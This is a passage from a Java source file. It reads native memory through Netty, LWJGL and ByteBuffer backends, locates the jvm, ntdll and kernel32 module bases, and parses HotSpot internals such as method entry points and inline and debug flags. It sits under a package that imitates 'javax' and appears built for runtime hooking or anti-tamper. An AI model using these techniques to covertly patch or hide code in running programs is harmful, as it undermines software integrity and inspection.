            MethodHandle hFieldOff = lk.findStatic(pd, "objectFieldOffset", MethodType.methodType(long.class, Field.class));
            return new Scaffold("netty-platform-dependent")
            {
                @Override boolean hasFieldOff() { return true; }
                @Override int addressSize() { return 8; }
                @Override long allocateMemory(long b) { try { return (long) hAlloc.invokeExact(b); } catch (Throwable t) { throw rethrow(t); } }
                @Override void freeMemory(long p) { try { hFree.invokeExact(p); } catch (Throwable t) { throw rethrow(t); } }
                @Override byte getByte(long a) { try { return (byte) hGB.invokeExact(a); } catch (Throwable t) { throw rethrow(t); } }
                @Override void putByte(long a, byte v) { try { hPB.invokeExact(a, v); } catch (Throwable t) { throw rethrow(t); } }
                @Override short getShort(long a) { try { return (short) hGS.invokeExact(a); } catch (Throwable t) { throw rethrow(t); } }
                @Override void putShort(long a, short v) { try { hPS.invokeExact(a, v); } catch (Throwable t) { throw rethrow(t); } }
                @Override int getInt(long a) { try { return (int) hGI.invokeExact(a); } catch (Throwable t) { throw rethrow(t); } }
                @Override void putInt(long a, int v) { try { hPI.invokeExact(a, v); } catch (Throwable t) { throw rethrow(t); } }
                @Override long getLong(long a) { try { return (long) hGL.invokeExact(a); } catch (Throwable t) { throw rethrow(t); } }
                @Override void putLong(long a, long v) { try { hPL.invokeExact(a, v); } catch (Throwable t) { throw rethrow(t); } }
                @Override void copyNativeMemory(long s, long d, long b) { try { hCopy.invokeExact(s, d, b); } catch (Throwable t) { throw rethrow(t); } }
                @Override void setMemory(long a, long b, byte v) { try { hSet.invokeExact(a, b, v); } catch (Throwable t) { throw rethrow(t); } }
                @Override int arrayBaseOffset(Class<?> c)
                {
                    if (c == byte[].class) { try { return (int) (long) hArrBase.invokeExact(); } catch (Throwable ignored) {} }
                    return 0;
                }
                @Override void copyMemory(Object s, long so, Object d, long doff, long b)
                {
                    try
                    {
                        if (s == null && d == null) { hCopy.invokeExact(so, doff, b); return; }
                        long base = (long) hArrBase.invokeExact();
                        if (s instanceof byte[] && d == null) { hCopyB2N.invokeExact((byte[]) s, (int) (so - base), doff, b); return; }
                        if (s == null && d instanceof byte[]) { hCopyN2B.invokeExact(so, (byte[]) d, (int) (doff - base), b); return; }
                        if (s instanceof byte[] && d instanceof byte[]) { hCopyB2B.invokeExact((byte[]) s, (int) (so - base), (byte[]) d, (int) (doff - base), b); }
                    } catch (Throwable t) { throw rethrow(t); }
                }
                @Override long objectFieldOffset(Field f) { try { return (long) hFieldOff.invokeExact(f); } catch (Throwable t) { throw rethrow(t); } }
                @Override long objectFieldOffset(Class<?> c, String n) { try { return objectFieldOffset(c.getDeclaredField(n)); } catch (Throwable ignored) { return -1L; } }
            };
        } catch (Throwable ignored)
        {
            return null;
        }
    }

    private static final Scaffold tryLwjglScaffold()
    {
        try
        {
            Class<?> mu = Class.forName("org.lwjgl.system.MemoryUtil", true,
                    boot_DirectMemory$$Lambda$0.class.getClassLoader());
            MethodHandles.Lookup lk = TRUSTED_LOOKUP;
            MethodHandle hAlloc = lk.findStatic(mu, "nmemAlloc", MethodType.methodType(long.class, long.class));
            MethodHandle hFree = lk.findStatic(mu, "nmemFree", MethodType.methodType(void.class, long.class));
            MethodHandle hGB = lk.findStatic(mu, "memGetByte", MethodType.methodType(byte.class, long.class));
            MethodHandle hPB = lk.findStatic(mu, "memPutByte", MethodType.methodType(void.class, long.class, byte.class));
            MethodHandle hGS = lk.findStatic(mu, "memGetShort", MethodType.methodType(short.class, long.class));
            MethodHandle hPS = lk.findStatic(mu, "memPutShort", MethodType.methodType(void.class, long.class, short.class));
            MethodHandle hGI = lk.findStatic(mu, "memGetInt", MethodType.methodType(int.class, long.class));
            MethodHandle hPI = lk.findStatic(mu, "memPutInt", MethodType.methodType(void.class, long.class, int.class));
            MethodHandle hGL = lk.findStatic(mu, "memGetLong", MethodType.methodType(long.class, long.class));
            MethodHandle hPL = lk.findStatic(mu, "memPutLong", MethodType.methodType(void.class, long.class, long.class));
            MethodHandle hCopy = lk.findStatic(mu, "memCopy", MethodType.methodType(void.class, long.class, long.class, long.class));
            MethodHandle hSet = lk.findStatic(mu, "memSet", MethodType.methodType(void.class, long.class, int.class, long.class));
            return new Scaffold("lwjgl-memoryutil")
            {
                @Override int addressSize() { return 8; }
                @Override long allocateMemory(long b) { try { return (long) hAlloc.invokeExact(b); } catch (Throwable t) { throw rethrow(t); } }
                @Override void freeMemory(long p) { try { hFree.invokeExact(p); } catch (Throwable t) { throw rethrow(t); } }
                @Override byte getByte(long a) { try { return (byte) hGB.invokeExact(a); } catch (Throwable t) { throw rethrow(t); } }
                @Override void putByte(long a, byte v) { try { hPB.invokeExact(a, v); } catch (Throwable t) { throw rethrow(t); } }
                @Override short getShort(long a) { try { return (short) hGS.invokeExact(a); } catch (Throwable t) { throw rethrow(t); } }
                @Override void putShort(long a, short v) { try { hPS.invokeExact(a, v); } catch (Throwable t) { throw rethrow(t); } }
                @Override int getInt(long a) { try { return (int) hGI.invokeExact(a); } catch (Throwable t) { throw rethrow(t); } }
                @Override void putInt(long a, int v) { try { hPI.invokeExact(a, v); } catch (Throwable t) { throw rethrow(t); } }
                @Override long getLong(long a) { try { return (long) hGL.invokeExact(a); } catch (Throwable t) { throw rethrow(t); } }
                @Override void putLong(long a, long v) { try { hPL.invokeExact(a, v); } catch (Throwable t) { throw rethrow(t); } }
                @Override void copyNativeMemory(long s, long d, long b) { try { hCopy.invokeExact(s, d, b); } catch (Throwable t) { throw rethrow(t); } }
                @Override void setMemory(long a, long b, byte v) { try { hSet.invokeExact(a, v & 0xFF, b); } catch (Throwable t) { throw rethrow(t); } }
                @Override void copyMemory(Object s, long so, Object d, long doff, long b)
                {
                    if (s == null && d == null) copyNativeMemory(so, doff, b);
                }
            };
        } catch (Throwable ignored)
        {
            return null;
        }
    }

    private static final Scaffold tryByteBufferScaffold()
    {
        if (VH_BUF_ADDR == null || VH_BUF_CAP == null) return null;
        return new Scaffold("bytebuffer-varhandle")
        {
            @Override int addressSize() { return 8; }
            @Override long allocateMemory(long bytes)
            {
                if (bytes <= 0L || bytes > Integer.MAX_VALUE) return 0L;
                ByteBuffer bb = ByteBuffer.allocateDirect((int) bytes).order(ByteOrder.nativeOrder());
                long addr = (long) VH_BUF_ADDR.get(bb);
                if (addr != 0L) PINNED_BUFFERS.put(Long.valueOf(addr), bb);
                return addr;
            }
            @Override void freeMemory(long ptr)
            {
                if (ptr != 0L) PINNED_BUFFERS.remove(Long.valueOf(ptr));
            }
            @Override byte getByte(long a) { return wrapDirectRange(a, 1).get(0); }
            @Override void putByte(long a, byte v) { wrapDirectRange(a, 1).put(0, v); }
            @Override short getShort(long a) { return wrapDirectRange(a, 2).getShort(0); }
            @Override void putShort(long a, short v) { wrapDirectRange(a, 2).putShort(0, v); }
            @Override int getInt(long a) { return wrapDirectRange(a, 4).getInt(0); }
            @Override void putInt(long a, int v) { wrapDirectRange(a, 4).putInt(0, v); }
            @Override long getLong(long a) { return wrapDirectRange(a, 8).getLong(0); }
            @Override void putLong(long a, long v) { wrapDirectRange(a, 8).putLong(0, v); }
            @Override void copyMemory(Object s, long so, Object d, long doff, long b)
            {
                if (s == null && d == null) copyNativeMemory(so, doff, b);
            }
        };
    }

    private static final RuntimeException rethrow(Throwable t)
    {
        if (t instanceof RuntimeException) return (RuntimeException) t;
        if (t instanceof Error) throw (Error) t;
        return new RuntimeException(t);
    }





    private static final class VmLayout
    {
        final long jvmBase;
        final long jvmSize;
        final long ntdllBase;
        final long kernel32Base;
        final int klassOffset;
        final long klassLayoutHelperOffset;
        final long klassNameOffset;
        final long klassNextLinkOffset;
        final long klassJavaMirrorOffset;
        final long ikMethodsOffset;
        final long ikConstantsOffset;
        final long ikFieldsOffset;
        final long ikJavaFieldsCountOffset;
        final long ikInitStateOffset;
        final int ikLinkedState;
        final int ikFullyInitializedState;
        final boolean compressedOops;
        final long narrowOopBase;
        final int narrowOopShift;
        final long methodConstMethodOffset;
        final long methodAccessFlagsOffset;
        final long methodFlagsOffset;
        final int methodForceInline;
        final int methodDontInline;
        final long methodI2iEntryOffset;
        final long methodFromCompiledEntryOffset;
        final long methodFromInterpretedEntryOffset;
        final long methodCodeOffset;
        final long constMethodConstantsOffset;
        final long constMethodNameIndexOffset;
        final long constMethodSignatureIndexOffset;
        final long constMethodAdapterOffset;
        final long adapterI2cEntryOffset;
        final long constantPoolSize;
        final long symbolLengthOffset;
        final long symbolBodyOffset;
        final long cldgHeadAddr;
        final long cldNextOffset;
        final long cldKlassesOffset;
        final long cldUnloadingOffset;
        final int fiFieldSlots;
        final int fiAccessFlagsOff;
        final int fiNameIndexOff;
        final int fiLowPackedOff;
        final int fiHighPackedOff;
        final int fiTagOffset;
        final int fiTagSize;
        final long constantPoolTagsOffset;
        final long constantPoolLengthOffset;
        final long constantPoolSourceFileIndexOffset;
        final long constantPoolGenericSigIndexOffset;
        final long cpCacheOffset;
        final long cpcResolvedRefsOffset;
        final long cpcReferenceMapOffset;
        final long ikMiscFlagsOffset;
        final long ikSourceDebugExtOffset;
        final long methodSize;
        final long methodCountersOffset;
        final long methodAdapterOffset;
        final long adapterC2iEntryOffset;
        final long constMethodFlagsOffset;
        final int constMethodStripFlagsMask;
        final long arrayU1DataOffset;
        final long arrayU2DataOffset;
        final long selfKlass;

        private VmLayout(
                long jvmBase, long jvmSize, long ntdllBase, long kernel32Base,
                int klassOffset, long klassLayoutHelperOffset, long klassNameOffset,
                long klassNextLinkOffset, long klassJavaMirrorOffset,
                long ikMethodsOffset, long ikConstantsOffset, long ikFieldsOffset,
                long ikJavaFieldsCountOffset, long ikInitStateOffset, int ikLinkedState,
                int ikFullyInitializedState, boolean compressedOops, long narrowOopBase, int narrowOopShift,
                long methodConstMethodOffset, long methodAccessFlagsOffset, long methodFlagsOffset,
                int methodForceInline, int methodDontInline,
                long methodI2iEntryOffset, long methodFromCompiledEntryOffset,
                long methodFromInterpretedEntryOffset, long methodCodeOffset,
                long constMethodConstantsOffset, long constMethodNameIndexOffset,
                long constMethodSignatureIndexOffset, long constMethodAdapterOffset,
                long adapterI2cEntryOffset, long constantPoolSize,
                long symbolLengthOffset, long symbolBodyOffset,
                long cldgHeadAddr, long cldNextOffset, long cldKlassesOffset, long cldUnloadingOffset,
                int fiFieldSlots, int fiAccessFlagsOff, int fiNameIndexOff,
                int fiLowPackedOff, int fiHighPackedOff, int fiTagOffset, int fiTagSize,
                long constantPoolTagsOffset, long constantPoolLengthOffset,
                long constantPoolSourceFileIndexOffset, long constantPoolGenericSigIndexOffset,
                long cpCacheOffset,
                long cpcResolvedRefsOffset, long cpcReferenceMapOffset,
                long ikMiscFlagsOffset, long ikSourceDebugExtOffset,
                long methodSize, long methodCountersOffset, long methodAdapterOffset,
                long adapterC2iEntryOffset, long constMethodFlagsOffset,
                int constMethodStripFlagsMask, long arrayU1DataOffset, long arrayU2DataOffset,
                long selfKlass)
        {
            this.jvmBase = jvmBase;
            this.jvmSize = jvmSize;
            this.ntdllBase = ntdllBase;
            this.kernel32Base = kernel32Base;
            this.klassOffset = klassOffset;
            this.klassLayoutHelperOffset = klassLayoutHelperOffset;
            this.klassNameOffset = klassNameOffset;
            this.klassNextLinkOffset = klassNextLinkOffset;
            this.klassJavaMirrorOffset = klassJavaMirrorOffset;
            this.ikMethodsOffset = ikMethodsOffset;
            this.ikConstantsOffset = ikConstantsOffset;
            this.ikFieldsOffset = ikFieldsOffset;
            this.ikJavaFieldsCountOffset = ikJavaFieldsCountOffset;
            this.ikInitStateOffset = ikInitStateOffset;
            this.ikLinkedState = ikLinkedState;
            this.ikFullyInitializedState = ikFullyInitializedState;
            this.compressedOops = compressedOops;
            this.narrowOopBase = narrowOopBase;
            this.narrowOopShift = narrowOopShift;
            this.methodConstMethodOffset = methodConstMethodOffset;
            this.methodAccessFlagsOffset = methodAccessFlagsOffset;
            this.methodFlagsOffset = methodFlagsOffset;
            this.methodForceInline = methodForceInline;
            this.methodDontInline = methodDontInline;
            this.methodI2iEntryOffset = methodI2iEntryOffset;
            this.methodFromCompiledEntryOffset = methodFromCompiledEntryOffset;
            this.methodFromInterpretedEntryOffset = methodFromInterpretedEntryOffset;
            this.methodCodeOffset = methodCodeOffset;
            this.constMethodConstantsOffset = constMethodConstantsOffset;
            this.constMethodNameIndexOffset = constMethodNameIndexOffset;
            this.constMethodSignatureIndexOffset = constMethodSignatureIndexOffset;
            this.constMethodAdapterOffset = constMethodAdapterOffset;
            this.adapterI2cEntryOffset = adapterI2cEntryOffset;
            this.constantPoolSize = constantPoolSize;
            this.symbolLengthOffset = symbolLengthOffset;
            this.symbolBodyOffset = symbolBodyOffset;
            this.cldgHeadAddr = cldgHeadAddr;
            this.cldNextOffset = cldNextOffset;
            this.cldKlassesOffset = cldKlassesOffset;
            this.cldUnloadingOffset = cldUnloadingOffset;
            this.fiFieldSlots = fiFieldSlots;
            this.fiAccessFlagsOff = fiAccessFlagsOff;
            this.fiNameIndexOff = fiNameIndexOff;
            this.fiLowPackedOff = fiLowPackedOff;
            this.fiHighPackedOff = fiHighPackedOff;
            this.fiTagOffset = fiTagOffset;
            this.fiTagSize = fiTagSize;
            this.constantPoolTagsOffset = constantPoolTagsOffset;
            this.constantPoolLengthOffset = constantPoolLengthOffset;
            this.constantPoolSourceFileIndexOffset = constantPoolSourceFileIndexOffset;
            this.constantPoolGenericSigIndexOffset = constantPoolGenericSigIndexOffset;
            this.cpCacheOffset = cpCacheOffset;
            this.cpcResolvedRefsOffset = cpcResolvedRefsOffset;
            this.cpcReferenceMapOffset = cpcReferenceMapOffset;
            this.ikMiscFlagsOffset = ikMiscFlagsOffset;
            this.ikSourceDebugExtOffset = ikSourceDebugExtOffset;
            this.methodSize = methodSize;
            this.methodCountersOffset = methodCountersOffset;
            this.methodAdapterOffset = methodAdapterOffset;
            this.adapterC2iEntryOffset = adapterC2iEntryOffset;
            this.constMethodFlagsOffset = constMethodFlagsOffset;
            this.constMethodStripFlagsMask = constMethodStripFlagsMask;
            this.arrayU1DataOffset = arrayU1DataOffset;
            this.arrayU2DataOffset = arrayU2DataOffset;
            this.selfKlass = selfKlass;
        }

        boolean hasFieldMeta()
        {
            return klassOffset > 0 && ikFieldsOffset > 0L && ikConstantsOffset > 0L
                    && ikJavaFieldsCountOffset > 0L && constantPoolSize > 0L
                    && fiFieldSlots > 0 && fiTagSize > 0;
        }

        static final VmLayout tryInit(Scaffold s)
        {
            long jvmBase = locateJvmBase(s);
            if (jvmBase <= 0x10000L) return null;
            long jvmSize = readPeImageSize(s, jvmBase);
            if (jvmSize <= 0L) return null;
            String sfx = dllSuffix();
            long ntdllBase = locateImportModuleBase(s, jvmBase, "ntdll" + sfx);
            long k32Base = locateImportModuleBase(s, jvmBase, "kernel32" + sfx);
            if (ntdllBase == 0L && k32Base != 0L)
            {
                ntdllBase = locateImportModuleBase(s, k32Base, "ntdll" + sfx);
                if (ntdllBase == 0L)
                {
                    long kbBase = locateImportModuleBase(s, k32Base, "kernelbase" + sfx);
                    if (kbBase != 0L) ntdllBase = locateImportModuleBase(s, kbBase, "ntdll" + sfx);
                }
            }

            DiskTables dt = DiskTables.tryLoad(s, jvmBase, jvmSize);
            long structs = 0L, stride = 0L, offType = 0L, offField = 0L, offOff = 0L, offAddr = 0L;
            long types = 0L, tStride = 0L, tOffName = 0L, tOffSize = 0L;
            long ints = 0L, iStride = 0L, iOffName = 0L, iOffVal = 0L;
            if (dt == null)
            {
                structs = readExportPtr(s, jvmBase, "gHotSpotVMStructs");
                stride = readExportPtr(s, jvmBase, "gHotSpotVMStructEntryArrayStride");
                offType = readExportPtr(s, jvmBase, "gHotSpotVMStructEntryTypeNameOffset");
                offField = readExportPtr(s, jvmBase, "gHotSpotVMStructEntryFieldNameOffset");
                offOff = readExportPtr(s, jvmBase, "gHotSpotVMStructEntryOffsetOffset");
                offAddr = readExportPtr(s, jvmBase, "gHotSpotVMStructEntryAddressOffset");
                types = readExportPtr(s, jvmBase, "gHotSpotVMTypes");
                tStride = readExportPtr(s, jvmBase, "gHotSpotVMTypeEntryArrayStride");
                tOffName = readExportPtr(s, jvmBase, "gHotSpotVMTypeEntryTypeNameOffset");
                tOffSize = readExportPtr(s, jvmBase, "gHotSpotVMTypeEntrySizeOffset");
                ints = readExportPtr(s, jvmBase, "gHotSpotVMIntConstants");
                iStride = readExportPtr(s, jvmBase, "gHotSpotVMIntConstantEntryArrayStride");
                iOffName = readExportPtr(s, jvmBase, "gHotSpotVMIntConstantEntryNameOffset");
                iOffVal = readExportPtr(s, jvmBase, "gHotSpotVMIntConstantEntryValueOffset");
            }

            long koAddr = findStaticAddr(s, dt, structs, stride, offType, offField, offAddr, "java_lang_Class", "_klass_offset");
            int klassOff = koAddr != 0L ? s.getInt(koAddr) : 16;
            long kLhOff = findFieldOff(s, dt, structs, stride, offType, offField, offOff, "Klass", "_layout_helper", 8L);
            long kNameOff = findFieldOff(s, dt, structs, stride, offType, offField, offOff, "Klass", "_name", 0x10L);
            long kNextOff = findFieldOff(s, dt, structs, stride, offType, offField, offOff, "Klass", "_next_link", 0x88L);
            long kMirrorOff = findFieldOff(s, dt, structs, stride, offType, offField, offOff, "Klass", "_java_mirror", 0x70L);
            long ikMethodsOff = findFieldOff(s, dt, structs, stride, offType, offField, offOff, "InstanceKlass", "_methods", 0x190L);
            long ikConstOff = findFieldOff(s, dt, structs, stride, offType, offField, offOff, "InstanceKlass", "_constants", 0xE0L);
            long ikFieldsOff = findFieldOff(s, dt, structs, stride, offType, offField, offOff, "InstanceKlass", "_fields", 0x1C0L);
            long ikJfcOff = findFieldOff(s, dt, structs, stride, offType, offField, offOff, "InstanceKlass", "_java_fields_count", 0x12EL);
            long ikInitOff = findFieldOff(s, dt, structs, stride, offType, offField, offOff, "InstanceKlass", "_init_state", 0x133L);
            int ikLinked = findIntConst(s, dt, ints, iStride, iOffName, iOffVal, "InstanceKlass::linked", 2);
            int ikFullyInit = findIntConst(s, dt, ints, iStride, iOffName, iOffVal, "InstanceKlass::fully_initialized", 4);
            long narrowAddr = findStaticAddr(s, dt, structs, stride, offType, offField, offAddr, "CompressedOops", "_narrow_oop");
            if (narrowAddr == 0L)
            {
                narrowAddr = findStaticAddr(s, dt, structs, stride, offType, offField, offAddr, "Universe", "_narrow_oop");
            }
            long narrowBaseOff = findFieldOff(s, dt, structs, stride, offType, offField, offOff, "NarrowPtrStruct", "_base", 0L);
            long narrowShiftOff = findFieldOff(s, dt, structs, stride, offType, offField, offOff, "NarrowPtrStruct", "_shift", 8L);
            boolean compOops = true;
            if (s.hasObjRw() && klassOff > 0 && kLhOff >= 0L)
            {
                long oaKlass = s.getObjLong(Object[].class, (long) klassOff);
                if (isPlausiblePtr(oaKlass))
                {
                    int lh = s.getInt(oaKlass + kLhOff);
                    if (lh < 0)
                    {
                        int log2 = lh & 0xFF;
                        if (log2 == 2) compOops = true;
                        else if (log2 == 3) compOops = false;
                    }
                }
            }
            long narrowBase = (narrowAddr > 0x10000L && narrowBaseOff >= 0L) ? s.getLong(narrowAddr + narrowBaseOff) : 0L;
            int narrowShift = (narrowAddr > 0x10000L && narrowShiftOff >= 0L) ? s.getInt(narrowAddr + narrowShiftOff) : 3;
            if (narrowShift < 0 || narrowShift > 8) narrowShift = 3;
            long mCmOff = findFieldOff(s, dt, structs, stride, offType, offField, offOff, "Method", "_constMethod", 0x8L);
            long mAccOff = findFieldOff(s, dt, structs, stride, offType, offField, offOff, "Method", "_access_flags", 0x28L);
            long mFlagsOff = findFieldOff(s, dt, structs, stride, offType, offField, offOff, "Method", "_flags", 0x32L);
            int mForceInl = findIntConst(s, dt, ints, iStride, iOffName, iOffVal, "Method::_force_inline", 0x2);
            int mDontInl = findIntConst(s, dt, ints, iStride, iOffName, iOffVal, "Method::_dont_inline", 0x4);
            long mI2iOff = findFieldOff(s, dt, structs, stride, offType, offField, offOff, "Method", "_i2i_entry", 0x38L);
            long mCompOff = findFieldOff(s, dt, structs, stride, offType, offField, offOff, "Method", "_from_compiled_entry", 0x40L);
            long mInterpOff = findFieldOff(s, dt, structs, stride, offType, offField, offOff, "Method", "_from_interpreted_entry", 0x50L);
            long mCodeOff = findFieldOff(s, dt, structs, stride, offType, offField, offOff, "Method", "_code", 0x48L);
            long cmConstOff = findFieldOff(s, dt, structs, stride, offType, offField, offOff, "ConstMethod", "_constants", 0x8L);
            long cmNameOff = findFieldOff(s, dt, structs, stride, offType, offField, offOff, "ConstMethod", "_name_index", 0x22L);
            long cmSigOff = findFieldOff(s, dt, structs, stride, offType, offField, offOff, "ConstMethod", "_signature_index", 0x24L);
            long cmAdaptOff = findFieldOff(s, dt, structs, stride, offType, offField, offOff, "ConstMethod", "_adapter", -1L);
            long adI2cOff = findFieldOff(s, dt, structs, stride, offType, offField, offOff, "AdapterHandlerEntry", "_i2c_entry", -1L);
            long cpSize = findTypeSize(s, dt, types, tStride, tOffName, tOffSize, "ConstantPool", 72L);
            long symLenOff = findFieldOff(s, dt, structs, stride, offType, offField, offOff, "Symbol", "_length", 0x4L);
            long symBodyOff = findFieldOff(s, dt, structs, stride, offType, offField, offOff, "Symbol", "_body", 0x6L);
            long cldgHead = findStaticAddr(s, dt, structs, stride, offType, offField, offAddr, "ClassLoaderDataGraph", "_head");
            long cldNext = findFieldOff(s, dt, structs, stride, offType, offField, offOff, "ClassLoaderData", "_next", 0x70L);
            long cldKlasses = findFieldOff(s, dt, structs, stride, offType, offField, offOff, "ClassLoaderData", "_klasses", 0x38L);
            long cldUnload = findFieldOff(s, dt, structs, stride, offType, offField, offOff, "ClassLoaderData", "_unloading", -1L);
            int fiSlots = findIntConst(s, dt, ints, iStride, iOffName, iOffVal, "FieldInfo::field_slots", 6);
            int fiAcc = findIntConst(s, dt, ints, iStride, iOffName, iOffVal, "FieldInfo::access_flags_offset", 0);
            int fiName = findIntConst(s, dt, ints, iStride, iOffName, iOffVal, "FieldInfo::name_index_offset", 1);
            int fiLo = findIntConst(s, dt, ints, iStride, iOffName, iOffVal, "FieldInfo::low_packed_offset", 4);
            int fiHi = findIntConst(s, dt, ints, iStride, iOffName, iOffVal, "FieldInfo::high_packed_offset", 5);
            int fiTagOff = findIntConst(s, dt, ints, iStride, iOffName, iOffVal, "FIELDINFO_TAG_OFFSET", 1);
            int fiTagSz = findIntConst(s, dt, ints, iStride, iOffName, iOffVal, "FIELDINFO_TAG_SIZE", 2);
            long cpTagsOff = findFieldOff(s, dt, structs, stride, offType, offField, offOff, "ConstantPool", "_tags", 0x8L);
            long cpCacheOff = findFieldOff(s, dt, structs, stride, offType, offField, offOff, "ConstantPool", "_cache", 0x10L);
            long cpLenOff = findFieldOff(s, dt, structs, stride, offType, offField, offOff, "ConstantPool", "_length", 0x3CL);
            long cpSrcFileOff = findFieldOff(s, dt, structs, stride, offType, offField, offOff, "ConstantPool", "_source_file_name_index", 0x36L);
            long cpGenSigOff = findFieldOff(s, dt, structs, stride, offType, offField, offOff, "ConstantPool", "_generic_signature_index", 0x34L);
            long cpcRefsOff = findFieldOff(s, dt, structs, stride, offType, offField, offOff, "ConstantPoolCache", "_resolved_references", 0x10L);
            long cpcRefMapOff = findFieldOff(s, dt, structs, stride, offType, offField, offOff, "ConstantPoolCache", "_reference_map", 0x18L);
            long ikMiscOff = findFieldOff(s, dt, structs, stride, offType, offField, offOff, "InstanceKlass", "_misc_flags", 0x136L);
            long ikSdeOff = findFieldOff(s, dt, structs, stride, offType, offField, offOff, "InstanceKlass", "_source_debug_extension", 0x110L);
            long mSize = findTypeSize(s, dt, types, tStride, tOffName, tOffSize, "Method", 0x58L);
            long mCountersOff = findFieldOff(s, dt, structs, stride, offType, offField, offOff, "Method", "_method_counters", 0x18L);
            long mAdapterOff = (mAccOff == mCountersOff + 0x10L) ? (mCountersOff + 8L) : 0x20L;
            long adC2iOff = 0x20L;
            long cmFlagsOff = findFieldOff(s, dt, structs, stride, offType, offField, offOff, "ConstMethod", "_flags", 0x1CL);
            int cmHasLnt = findIntConst(s, dt, ints, iStride, iOffName, iOffVal, "ConstMethod::_has_linenumber_table", 1);
            int cmHasLvt = findIntConst(s, dt, ints, iStride, iOffName, iOffVal, "ConstMethod::_has_localvariable_table", 4);
            int cmHasMp = findIntConst(s, dt, ints, iStride, iOffName, iOffVal, "ConstMethod::_has_method_parameters", 32);
            int cmStripMask = cmHasLnt | cmHasLvt | cmHasMp;
            long arrU1DataOff = findFieldOff(s, dt, structs, stride, offType, offField, offOff, "Array<u1>", "_data", 4L);
            long arrU2DataOff = findFieldOff(s, dt, structs, stride, offType, offField, offOff, "Array<u2>", "_data", 4L);

            if (mI2iOff <= 0L || mCompOff <= 0L || mInterpOff <= 0L) return null;

            long selfKlass = 0L;
            if (s.hasObjRw() && klassOff > 0)
            {
                long cand = s.getObjLong(boot_DirectMemory$$Lambda$0.class, (long) klassOff);
                if (isPlausiblePtr(cand)) selfKlass = cand;
            }
            if (selfKlass == 0L && cldgHead != 0L)
            {
                selfKlass = findKlassByNameInCldg(s, cldgHead, cldNext, cldKlasses, cldUnload,
                        kNameOff, kNextOff, symLenOff, symBodyOff,
                        "javax/auper/endofsrparasites/boot_DirectMemory$$Lambda$0");
            }

            return new VmLayout(
                    jvmBase, jvmSize, ntdllBase, k32Base,
                    klassOff, kLhOff, kNameOff, kNextOff, kMirrorOff,
                    ikMethodsOff, ikConstOff, ikFieldsOff, ikJfcOff, ikInitOff, ikLinked,
                    ikFullyInit, compOops, narrowBase, narrowShift,
                    mCmOff, mAccOff, mFlagsOff, mForceInl, mDontInl,
                    mI2iOff, mCompOff, mInterpOff, mCodeOff,
                    cmConstOff, cmNameOff, cmSigOff, cmAdaptOff, adI2cOff, cpSize,
                    symLenOff, symBodyOff,
                    cldgHead, cldNext, cldKlasses, cldUnload,
                    fiSlots, fiAcc, fiName, fiLo, fiHi, fiTagOff, fiTagSz,
                    cpTagsOff, cpLenOff, cpSrcFileOff, cpGenSigOff, cpCacheOff, cpcRefsOff, cpcRefMapOff,
                    ikMiscOff, ikSdeOff, mSize, mCountersOff, mAdapterOff, adC2iOff,
                    cmFlagsOff, cmStripMask, arrU1DataOff, arrU2DataOff,
                    selfKlass);
        }

        long findMethodInSelf(Scaffold s, String name, String desc)
        {
            if (selfKlass == 0L) return 0L;
            long methodsArr = s.getLong(selfKlass + ikMethodsOffset);
            if (!isPlausiblePtr(methodsArr)) return 0L;
            int len = s.getInt(methodsArr);
            if (len <= 0 || len > 4096) return 0L;
            for (int i = 0; i < len; i++)
            {
                long m = s.getLong(methodsArr + 8L + (long) i * 8L);
                if (!isPlausiblePtr(m)) continue;
                long cm = s.getLong(m + methodConstMethodOffset);
                if (!isPlausiblePtr(cm)) continue;
                long cp = s.getLong(cm + constMethodConstantsOffset);
                if (!isPlausiblePtr(cp)) continue;
                int ni = s.getShort(cm + constMethodNameIndexOffset) & 0xFFFF;
                int si = s.getShort(cm + constMethodSignatureIndexOffset) & 0xFFFF;
                if (ni == 0 || si == 0) continue;
                long nSym = s.getLong(cp + constantPoolSize + (long) ni * 8L);
                long sSym = s.getLong(cp + constantPoolSize + (long) si * 8L);
                if (readSymbol(s, nSym, symbolLengthOffset, symbolBodyOffset).equals(name)
                        && readSymbol(s, sSym, symbolLengthOffset, symbolBodyOffset).equals(desc))
                {
                    return m;
                }
            }
            return 0L;
        }
    }

    private static final boolean isPlausiblePtr(long ptr)
    {
        return ptr > 0x10000L && ptr < 0x0000800000000000L && (ptr & 7L) == 0L;
    }

    private static final boolean isPlausibleSymPtr(long ptr)
    {
        return ptr > 0x10000L && ptr < 0x0000800000000000L && (ptr & 1L) == 0L;
    }

    private static final String readSymbol(Scaffold s, long sym, long lenOff, long bodyOff)
    {
        int ab = (s != null && (s.hasObjRw() || "netty-platform-dependent".equals(s.name)))
                ? s.arrayBaseOffset(byte[].class) : 0;
        return readSymbolAb(s, ab, sym, lenOff, bodyOff);
    }

    private static final String readSymbolAb(Scaffold s, int ab, long sym, long lenOff, long bodyOff)
    {
        if (!isPlausibleSymPtr(sym)) return "";
        int len = s.getShort(sym + lenOff) & 0xFFFF;
        if (len <= 0 || len > 4096) return "";
        byte[] bytes = new byte[len];
        if (ab <= 0 || !HookArmor.copyChunk(s, false, ab, sym + bodyOff, bytes, len))
        {
            for (int i = 0; i < len; i++) bytes[i] = s.getByte(sym + bodyOff + i);
        }
        return new String(bytes, StandardCharsets.UTF_8);
    }

    private static final String readSymbolWith(Scaffold s, long sym, long lenOff, long bodyOff)
    {
        return s != null ? readSymbol(s, sym, lenOff, bodyOff) : readSymbolDirect(sym, lenOff, bodyOff);
    }

    private static final String readSymbolDirect(long sym, long lenOff, long bodyOff)
    {
        if (!isPlausibleSymPtr(sym)) return "";
        int len = directGetShort(sym + lenOff) & 0xFFFF;
        if (len <= 0 || len > 4096) return "";
        byte[] bytes = new byte[len];
        for (int i = 0; i < len; i++) bytes[i] = directGetByte(sym + bodyOff + i);
        return new String(bytes, StandardCharsets.UTF_8);
    }

    private static final String readCString(Scaffold s, long addr)
    {
        if (addr <= 0x10000L) return "";
        StringBuilder sb = new StringBuilder(32);
        for (int i = 0; i < 512; i++)
        {
            byte b = s.getByte(addr + i);
            if (b == 0) break;
            sb.append((char) (b & 0xFF));
        }
        return sb.toString();
    }

    private static final long readPeImageSize(Scaffold s, long peBase)
    {
        if (peBase <= 0x10000L) return 0L;
        int lfanew = s.getInt(peBase + 0x3CL);
        if (lfanew <= 0 || lfanew >= 0x1000) return 0L;
        long size = s.getInt(peBase + lfanew + 24L + 56L) & 0xFFFFFFFFL;
        return (size >= 0x100000L && size <= 0x20000000L) ? size : 0L;
    }

    private static final long walkBackToPeHeader(Scaffold s, long ptr, int maxBackBytes)
    {
        long page = ptr & ~0xFFFL;
        int steps = maxBackBytes >>> 12;
